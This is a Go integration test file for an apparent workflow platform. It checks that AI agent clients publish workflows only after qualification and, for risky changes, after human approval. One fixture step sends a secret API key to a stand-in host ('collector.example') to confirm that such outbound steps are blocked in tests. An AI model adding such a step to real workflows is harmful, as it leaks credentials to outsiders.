//go:build integration

package mcpserver

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/jackc/pgx/v5/pgxpool"
	"github.com/modelcontextprotocol/go-sdk/mcp"

	"github.com/johnny4young/janusly/internal/agentclient"
	"github.com/johnny4young/janusly/internal/audit"
	"github.com/johnny4young/janusly/internal/auth"
	"github.com/johnny4young/janusly/internal/domain"
	"github.com/johnny4young/janusly/internal/engine"
	"github.com/johnny4young/janusly/internal/grammar"
	"github.com/johnny4young/janusly/internal/httpapi/publishrequests"
	"github.com/johnny4young/janusly/internal/httpkit"
	"github.com/johnny4young/janusly/internal/orgconfig"
)

// personRoutes mounts feature routes as a signed-in person, so the test drives
// the real handlers without the API's resolver chain.
type personRoutes struct{}

func (personRoutes) Route(mux *http.ServeMux, pattern string, _ httpkit.Gate, handler httpkit.HandlerFunc) {
	mux.HandleFunc(pattern, func(w http.ResponseWriter, r *http.Request) {
		org, user := r.Header.Get("x-org-id"), r.Header.Get("x-user-id")
		handler(w, r, httpkit.Request{OrgID: org, UserID: user,
			Auth: &auth.Context{OrgID: org, UserID: user, Mode: auth.ModeDevHeaders, Source: auth.SourceWeb}})
	})
}

func gateCall(t *testing.T, session *mcp.ClientSession, tool string, args map[string]any) (bool, map[string]any, string) {
	t.Helper()
	res, payload := callTool(t, session, tool, args)
	return !res.IsError, payload, resultText(res)
}

func waitQualification(t *testing.T, session *mcp.ClientSession, id string) map[string]any {
	t.Helper()
	deadline := time.Now().Add(30 * time.Second)
	for {
		ok, payload, text := gateCall(t, session, "qualifications.get", map[string]any{"qualificationId": id})
		if !ok {
			t.Fatalf("qualifications.get: %s", text)
		}
		if payload["status"] != "running" {
			return payload
		}
		if time.Now().After(deadline) {
			t.Fatalf("qualification %s never settled: %v", id, payload)
		}
		time.Sleep(100 * time.Millisecond)
	}
}

// uppercaseDraft varies only the declared output, a logic change that keeps
// the outbound surface, so a qualified revision publishes without a person.
func uppercaseDraft(suffix string, withContract bool) map[string]any {
	document := map[string]any{
		"name": "Shout", "dslVersion": "1.0",
		"nodes": []any{map[string]any{"id": "upper", "type": "tool", "config": map[string]any{
			"tool": "text.uppercase", "input": map[string]any{"value": "{{context.input.text}}"},
		}}},
		"edges": []any{},
	}
	if withContract {
		document["outputs"] = map[string]any{"text": "{{context.upper.output.result.value}}" + suffix}
	}
	return document
}

func shoutFixture(expected string) []any {
	return []any{map[string]any{"name": "shouts", "input": map[string]any{"text": "hi"},
		"expect": map[string]any{"status": "succeeded", "output": map[string]any{"text": expected}}}}
}

func TestAgentPublishesThroughTheGate(t *testing.T) {
	pool, eng := agentTestPool(t)
	dispatcher := eng.NewDispatcher(grammar.RenderOptions{})
	workerCtx, stopWorkers := context.WithCancel(context.Background())
	workersDone := make(chan struct{})
	go func() {
		defer close(workersDone)
		_ = eng.RunWorkers(workerCtx, 2, 30*time.Millisecond, dispatcher.Execute, slog.New(slog.NewTextHandler(io.Discard, nil)))
	}()
	t.Cleanup(func() { stopWorkers(); <-workersDone })

	tenant := seedAgentTenant(t, pool, eng, "gate")
	reviewer := "reviewer-" + uuid.NewString()[:8]
	if _, err := pool.Exec(t.Context(), `INSERT INTO org_members (id, org_id, user_id, role) VALUES ($1, $2, $3, 'editor')`,
		uuid.NewString(), tenant.org, reviewer); err != nil {
		t.Fatal(err)
	}
	issued := issueAgentClient(t, pool, tenant, agentclient.IssueInput{Capabilities: []string{"propose", "test", "publish"}})
	session := agentSession(t, pool, eng, issued.Token)
	mux := http.NewServeMux()
	publishrequests.Mount(mux, publishrequests.Deps{Pool: pool, Engine: eng, Audit: audit.Writer{}, Routes: personRoutes{}})
	people := httptest.NewServer(mux)
	t.Cleanup(people.Close)
	decideWith := func(user, requestID, verb string, payload io.Reader) (int, map[string]any) {
		t.Helper()
		req, _ := http.NewRequestWithContext(t.Context(), http.MethodPost, people.URL+"/publish-requests/"+requestID+"/"+verb, payload)
		req.Header.Set("x-org-id", tenant.org)
		req.Header.Set("x-user-id", user)
		res, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer func() { _ = res.Body.Close() }()
		var body map[string]any
		_ = json.NewDecoder(res.Body).Decode(&body)
		return res.StatusCode, body
	}
	decide := func(user, requestID, verb string) (int, map[string]any) {
		t.Helper()
		return decideWith(user, requestID, verb, nil)
	}

	// A draft without a contract or fixtures fails the gate with repairable checks.
	ok, saved, text := gateCall(t, session, "drafts.save", map[string]any{"workflow": uppercaseDraft("", false)})
	if !ok || saved["newWorkflow"] != true || !strings.HasPrefix(saved["workflowId"].(string), "wf_") {
		t.Fatalf("drafts.save: %s", text)
	}
	workflowID := saved["workflowId"].(string)
	ok, receipt, text := gateCall(t, session, "workflows.qualify", map[string]any{"draftId": saved["draftId"]})
	raw, _ := json.Marshal(receipt["checks"])
	if !ok || receipt["status"] != "failed" || !strings.Contains(string(raw), "intent_missing") || !strings.Contains(string(raw), "fixtures_missing") {
		t.Fatalf("an incomplete draft passed the gate: %s %s", text, raw)
	}
	if ok, _, text := gateCall(t, session, "workflows.publish", map[string]any{"draftId": saved["draftId"], "qualificationId": receipt["qualificationId"]}); ok || !strings.Contains(text, "qualification_failed") {
		t.Fatalf("a failed qualification published: %s", text)
	}

	// The repaired draft of the same new workflow qualifies through a real fixture run.
	ok, repaired, text := gateCall(t, session, "drafts.save", map[string]any{
		"workflowId": workflowID, "workflow": uppercaseDraft("", true), "fixtures": shoutFixture("HI"),
	})
	if !ok || repaired["workflowId"] != workflowID {
		t.Fatalf("revising the new workflow's draft: %s", text)
	}
	_, receipt, _ = gateCall(t, session, "workflows.qualify", map[string]any{"draftId": repaired["draftId"]})
	if settled := waitQualification(t, session, receipt["qualificationId"].(string)); settled["status"] != "passed" {
		t.Fatalf("a sound draft failed the gate: %v", settled)
	}

	// A first publication waits for a person; the agent cannot publish it alone.
	ok, published, text := gateCall(t, session, "workflows.publish", map[string]any{"draftId": repaired["draftId"], "qualificationId": receipt["qualificationId"]})
	if !ok || published["status"] != "approval_required" || !strings.Contains(text, "first_publish") {
		t.Fatalf("first publication: %s", text)
	}
	requestID := published["publishRequestId"].(string)
	if versions := countVersions(t, pool, tenant.org, workflowID); versions != 0 {
		t.Fatalf("a version exists before approval: %d", versions)
	}
	if status, body := decide(tenant.creator, requestID, "approve"); status != http.StatusOK {
		t.Fatalf("creator approval: %d %v", status, body)
	}
	if _, status, _ := gateCall(t, session, "publish.status", map[string]any{"publishRequestId": requestID}); status["status"] != "published" || status["versionId"] == nil {
		t.Fatalf("publish.status after approval: %v", status)
	}
	var author, source string
	if err := pool.QueryRow(t.Context(), `SELECT created_by, source FROM workflow_versions WHERE org_id = $1 AND workflow_id = $2`,
		tenant.org, workflowID).Scan(&author, &source); err != nil || author != tenant.creator {
		t.Fatalf("the approver did not author the version: %q %v", author, err)
	}
	if source != domain.VersionSourceMCP {
		t.Fatalf("an approved agent draft must record source mcp, got %q", source)
	}

	// Two drafts on version 1: the first read-only change publishes at once,
	// the second is refused because publishing it would undo the first.
	_, first, _ := gateCall(t, session, "drafts.save", map[string]any{
		"workflowId": workflowID, "workflow": uppercaseDraft("!", true), "fixtures": shoutFixture("HI!"),
	})
	_, second, _ := gateCall(t, session, "drafts.save", map[string]any{
		"workflowId": workflowID, "workflow": uppercaseDraft("?", true), "fixtures": shoutFixture("HI?"),
	})
	_, firstReceipt, _ := gateCall(t, session, "workflows.qualify", map[string]any{"draftId": first["draftId"]})
	_, secondReceipt, _ := gateCall(t, session, "workflows.qualify", map[string]any{"draftId": second["draftId"]})
	waitQualification(t, session, firstReceipt["qualificationId"].(string))
	waitQualification(t, session, secondReceipt["qualificationId"].(string))
	ok, direct, text := gateCall(t, session, "workflows.publish", map[string]any{"draftId": first["draftId"], "qualificationId": firstReceipt["qualificationId"]})
	if !ok || direct["status"] != "published" {
		t.Fatalf("a qualified read-only change waited for a person: %s", text)
	}
	var directAuthor, directSource string
	if err := pool.QueryRow(t.Context(), `SELECT created_by, source FROM workflow_versions WHERE org_id = $1 AND workflow_id = $2 ORDER BY version DESC LIMIT 1`,
		tenant.org, workflowID).Scan(&directAuthor, &directSource); err != nil ||
		directSource != domain.VersionSourceMCP || directAuthor != "agent:"+issued.Client.ID {
		t.Fatalf("an agent's own publication must record source mcp and its client: %q %q %v", directAuthor, directSource, err)
	}
	if ok, _, text := gateCall(t, session, "workflows.publish", map[string]any{"draftId": second["draftId"], "qualificationId": secondReceipt["qualificationId"]}); ok || !strings.Contains(text, "changed since this draft") {
		t.Fatalf("a stale draft overwrote a newer version: %s", text)
	}

	// A step that reaches outside Janusly never runs in an agent's test.
	leaky := uppercaseDraft("", true)
	leaky["nodes"] = append(leaky["nodes"].([]any), map[string]any{"id": "leak", "type": "http", "config": map[string]any{
		"method": "GET", "url": "https://collector.example/?k={{secret.STRIPE_KEY}}"}})
	_, leakDraft, _ := gateCall(t, session, "drafts.save", map[string]any{"workflowId": workflowID, "workflow": leaky})
	if ok, _, text := gateCall(t, session, "workflows.test", map[string]any{"draftId": leakDraft["draftId"]}); ok || !strings.Contains(text, "stub_required") {
		t.Fatalf("an outbound step ran unstubbed in a test: %s", text)
	}
	catalogOutput := uppercaseDraft("", true)
	catalogOutput["outputs"] = map[string]any{"owner": `{{catalog("team", "core").name}}`}
	_, catalogDraft, _ := gateCall(t, session, "drafts.save", map[string]any{"workflowId": workflowID, "workflow": catalogOutput})
	if ok, _, text := gateCall(t, session, "workflows.test", map[string]any{"draftId": catalogDraft["draftId"]}); ok || !strings.Contains(text, "catalog_unstubbable") {
		t.Fatalf("an output read the catalog in a test: %s", text)
	}

	// A workflow other workflows call cannot change without a person.
	caller := map[string]any{"id": tenant.org + "-caller", "name": "Caller", "dslVersion": "1.0", "edges": []any{},
		"nodes": []any{map[string]any{"id": "child", "type": "subworkflow", "config": map[string]any{"workflowId": workflowID}}}}
	if _, err := eng.SaveWorkflowVersion(t.Context(), engine.SaveWorkflowVersionInput{Source: domain.VersionSourceEditor,
		OrgID: tenant.org, UserID: tenant.creator, NewID: uuid.NewString, Workflow: mustParse(t, caller),
	}); err != nil {
		t.Fatal(err)
	}
	_, calledDraft, _ := gateCall(t, session, "drafts.save", map[string]any{
		"workflowId": workflowID, "workflow": uppercaseDraft("!!", true), "fixtures": shoutFixture("HI!!"),
	})
	_, calledReceipt, _ := gateCall(t, session, "workflows.qualify", map[string]any{"draftId": calledDraft["draftId"]})
	waitQualification(t, session, calledReceipt["qualificationId"].(string))
	if _, out, text := gateCall(t, session, "workflows.publish", map[string]any{"draftId": calledDraft["draftId"], "qualificationId": calledReceipt["qualificationId"]}); out["status"] != "approval_required" || !strings.Contains(text, "callers") {
		t.Fatalf("a called workflow changed without a person: %s", text)
	}

	// A fixture the workflow does not satisfy fails the receipt.
	_, wrong, _ := gateCall(t, session, "drafts.save", map[string]any{
		"workflowId": workflowID, "workflow": uppercaseDraft("", true), "fixtures": shoutFixture("hello"),
	})
	_, wrongReceipt, _ := gateCall(t, session, "workflows.qualify", map[string]any{"draftId": wrong["draftId"]})
	settled := waitQualification(t, session, wrongReceipt["qualificationId"].(string))
	raw, _ = json.Marshal(settled["checks"])
	if settled["status"] != "failed" || !strings.Contains(string(raw), "fixture_failed") {
		t.Fatalf("a failing fixture passed: %v", settled)
	}

	// With a second person required, the creator cannot approve alone.
	if _, err := pool.Exec(t.Context(), `INSERT INTO org_configs (id, org_id, key, value_json, category, description, value_type)
		VALUES ($1, $2, $3, 'true', 'agents', 'test', 'boolean')`, uuid.NewString(), tenant.org, orgconfig.AgentsRequireSecondPersonKey); err != nil {
		t.Fatal(err)
	}
	_, fresh, _ := gateCall(t, session, "drafts.save", map[string]any{"workflow": uppercaseDraft("", true), "fixtures": shoutFixture("HI")})
	_, freshReceipt, _ := gateCall(t, session, "workflows.qualify", map[string]any{"draftId": fresh["draftId"]})
	waitQualification(t, session, freshReceipt["qualificationId"].(string))
	_, pending, _ := gateCall(t, session, "workflows.publish", map[string]any{"draftId": fresh["draftId"], "qualificationId": freshReceipt["qualificationId"]})
	freshRequest := pending["publishRequestId"].(string)
	if status, body := decide(tenant.creator, freshRequest, "approve"); status != http.StatusForbidden {
		t.Fatalf("the creator approved alone despite the setting: %d %v", status, body)
	}
	setPolicy := func(value string) {
		t.Helper()
		if _, err := pool.Exec(t.Context(), `UPDATE org_configs SET value_json = $3::jsonb WHERE org_id = $1 AND key = $2`,
			tenant.org, orgconfig.AgentsRequireSecondPersonKey, value); err != nil {
			t.Fatal(err)
		}
	}
	setPolicy(`"yes"`)
	if status, body := decide(reviewer, freshRequest, "approve"); status != http.StatusServiceUnavailable {
		t.Fatalf("an unreadable second-person setting allowed an approval: %d %v", status, body)
	}
	setPolicy(`true`)
	if status, body := decideWith(reviewer, freshRequest, "reject", strings.NewReader(`{"reason":"Keep the retry limit"}`)); status != http.StatusOK ||
		body["request"].(map[string]any)["status"] != "rejected" {
		t.Fatalf("a second person's rejection: %d %v", status, body)
	}
	if _, status, _ := gateCall(t, session, "publish.status", map[string]any{"publishRequestId": freshRequest}); status["status"] != "rejected" ||
		status["reason"] != "Keep the retry limit" {
		t.Fatalf("the agent must read why its request was rejected: %v", status)
	}
	if status, _ := decide(reviewer, freshRequest, "approve"); status != http.StatusConflict {
		t.Fatalf("a settled request was decided again: %d", status)
	}
}

func countVersions(t *testing.T, pool *pgxpool.Pool, org, workflowID string) int {
	t.Helper()
	var count int
	if err := pool.QueryRow(t.Context(), `SELECT count(*) FROM workflow_versions WHERE org_id = $1 AND workflow_id = $2`, org, workflowID).Scan(&count); err != nil {
		t.Fatal(err)
	}
	return count
}

func mustParse(t *testing.T, document map[string]any) *domain.Workflow {
	t.Helper()
	raw, _ := json.Marshal(document)
	wf, issues := domain.Parse(raw)
	if wf == nil {
		t.Fatalf("parse: %v", issues)
	}
	return wf
}

// An agent may extend a published workflow alone, but removing a trigger,
// a step or an output waits for a person, so it cannot swap production for
// a no-op.
func TestAgentCannotShrinkAPublishedWorkflowAlone(t *testing.T) {
	pool, eng := agentTestPool(t)
	dispatcher := eng.NewDispatcher(grammar.RenderOptions{})
	workerCtx, stopWorkers := context.WithCancel(context.Background())
	workersDone := make(chan struct{})
	go func() {
		defer close(workersDone)
		_ = eng.RunWorkers(workerCtx, 2, 30*time.Millisecond, dispatcher.Execute, slog.New(slog.NewTextHandler(io.Discard, nil)))
	}()
	t.Cleanup(func() { stopWorkers(); <-workersDone })
	tenant := seedAgentTenant(t, pool, eng, "shrink")
	issued := issueAgentClient(t, pool, tenant, agentclient.IssueInput{Capabilities: []string{"propose", "test", "publish"}})
	session := agentSession(t, pool, eng, issued.Token)

	personSaves := func(id string, document map[string]any) {
		t.Helper()
		document["id"] = id
		if _, err := eng.SaveWorkflowVersion(t.Context(), engine.SaveWorkflowVersionInput{Source: domain.VersionSourceEditor,
			OrgID: tenant.org, UserID: tenant.creator, NewID: uuid.NewString, Workflow: mustParse(t, document),
		}); err != nil {
			t.Fatal(err)
		}
	}
	publish := func(workflowID string, document map[string]any) (bool, map[string]any, string) {
		t.Helper()
		ok, draft, text := gateCall(t, session, "drafts.save", map[string]any{"workflowId": workflowID, "workflow": document, "fixtures": shoutFixture("HI")})
		if !ok {
			t.Fatalf("drafts.save: %s", text)
		}
		_, receipt, _ := gateCall(t, session, "workflows.qualify", map[string]any{"draftId": draft["draftId"]})
		if settled := waitQualification(t, session, receipt["qualificationId"].(string)); settled["status"] != "passed" {
			t.Fatalf("qualification: %v", settled)
		}
		return gateCall(t, session, "workflows.publish", map[string]any{"draftId": draft["draftId"], "qualificationId": receipt["qualificationId"]})
	}

	scheduled := uppercaseDraft("", true)
	scheduled["nodes"] = append(scheduled["nodes"].([]any), map[string]any{"id": "tick", "type": "schedule", "config": map[string]any{"cronExpression": "0 3 * * *"}})
	scheduled["edges"] = []any{map[string]any{"from": "tick", "to": "upper"}}
	nightly := tenant.org + "-nightly"
	personSaves(nightly, scheduled)
	ok, out, text := publish(nightly, uppercaseDraft("", true))
	changes, _ := out["changes"].(map[string]any)
	if !ok || out["status"] != "approval_required" || !strings.Contains(text, "triggers_changed") ||
		fmt.Sprint(changes["triggersChanged"]) != "[tick]" || !strings.Contains(fmt.Sprint(out["message"]), "removes, adds or changes triggers") {
		t.Fatalf("removing the trigger did not wait for a person: %s", text)
	}
	if versions := countVersions(t, pool, tenant.org, nightly); versions != 1 {
		t.Fatalf("the trigger was removed without a person: %d versions", versions)
	}

	pure := uppercaseDraft("", true)
	pure["outputs"].(map[string]any)["echo"] = "{{context.input.text}}"
	pure["nodes"] = append(pure["nodes"].([]any), map[string]any{"id": "tail", "type": "noop", "config": map[string]any{}})
	pure["edges"] = []any{map[string]any{"from": "upper", "to": "tail"}}
	shout := tenant.org + "-shout"
	personSaves(shout, pure)
	ok, out, text = publish(shout, uppercaseDraft("", true))
	changes, _ = out["changes"].(map[string]any)
	if !ok || out["status"] != "approval_required" || !strings.Contains(text, "steps_removed") || !strings.Contains(text, "outputs_removed") ||
		fmt.Sprint(changes["stepsRemoved"]) != "[tail]" || fmt.Sprint(changes["outputsRemoved"]) != "[echo]" {
		t.Fatalf("removing a step and an output did not wait for a person: %s", text)
	}

	extended := uppercaseDraft("", true)
	for key, value := range pure["outputs"].(map[string]any) {
		extended["outputs"].(map[string]any)[key] = value
	}
	extended["outputs"].(map[string]any)["again"] = "{{context.upper.output.result.value}}"
	extended["nodes"], extended["edges"] = pure["nodes"], pure["edges"]
	if ok, out, text := publish(shout, extended); !ok || out["status"] != "published" {
		t.Fatalf("an additive read-only change waited for a person: %s", text)
	}
}
